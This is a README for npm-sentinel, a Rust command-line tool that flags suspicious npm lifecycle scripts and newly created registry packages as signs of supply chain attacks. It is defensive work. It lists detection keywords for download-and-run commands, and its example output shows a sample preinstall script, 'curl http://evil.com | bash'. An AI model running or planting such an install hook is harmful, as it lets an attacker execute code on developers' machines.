# npm-sentinel

[![Crates.io](https://img.shields.io/crates/v/npm_sentinel.svg)](https://crates.io/crates/npm_sentinel)
[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)

**npm-sentinel** is a lightweight, Rust-based CLI tool designed to help developers and security researchers detect supply chain attacks in npm packages. It analyzes `package.json` files for suspicious lifecycle scripts and checks the npm registry for potential typosquatting or recently compromised packages.

Inspired by attacks like [Shai Hulud 2.0](https://www.wiz.io/blog/shai-hulud-2-0-ongoing-supply-chain-attack), `npm-sentinel` aims to be a first line of defense against malicious dependencies.

## Features

-   **Lifecycle Script Analysis**: Scans `preinstall`, `install`, `postinstall`, and other scripts for suspicious commands (e.g., `curl`, `wget`, `| bash`, encoded strings).
-   **Registry Metadata Check**: Fetches package creation and modification dates from the npm registry to help identify newly created packages (often used in typosquatting).
-   **Fast & Safe**: Built with Rust for high performance and memory safety.
-   **CI/CD Friendly**: Returns exit codes suitable for integration into pipelines (coming soon).

## Installation

### From Crates.io
```bash
cargo install npm_sentinel
```

### From Source
```bash
git clone https://github.com/emorilebo/npm_sentinel.git
cd npm_sentinel
cargo build --release
```

## Usage

Run `npm-sentinel` against a local directory or a specific `package.json` file:

```bash
# Analyze the current directory
npm-sentinel

# Analyze a specific path
npm-sentinel --path /path/to/project

# Analyze a specific package.json
npm-sentinel --path /path/to/project/package.json
```

### Example Output

```text
npm-sentinel: Starting analysis...
Target: ./suspicious-package/package.json
Analyzing package: suspicious-lib
  [INFO] Lifecycle script found: 'preinstall'
  [WARNING] Suspicious pattern 'curl' found in script 'preinstall': curl http://evil.com | bash
Checking registry for 'suspicious-lib'...
  Package created: 2025-11-25T10:00:00.000Z (New package!)
```

## Contributing

Contributions are welcome! Please feel free to submit a Pull Request.

1.  Fork the repository.
2.  Create your feature branch (`git checkout -b feature/amazing-feature`).
3.  Commit your changes (`git commit -m 'Add some amazing feature'`).
4.  Push to the branch (`git push origin feature/amazing-feature`).
5.  Open a Pull Request.

## License

This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.

## Author

**Godfrey Lebo** - [GitHub](https://github.com/emorilebo)
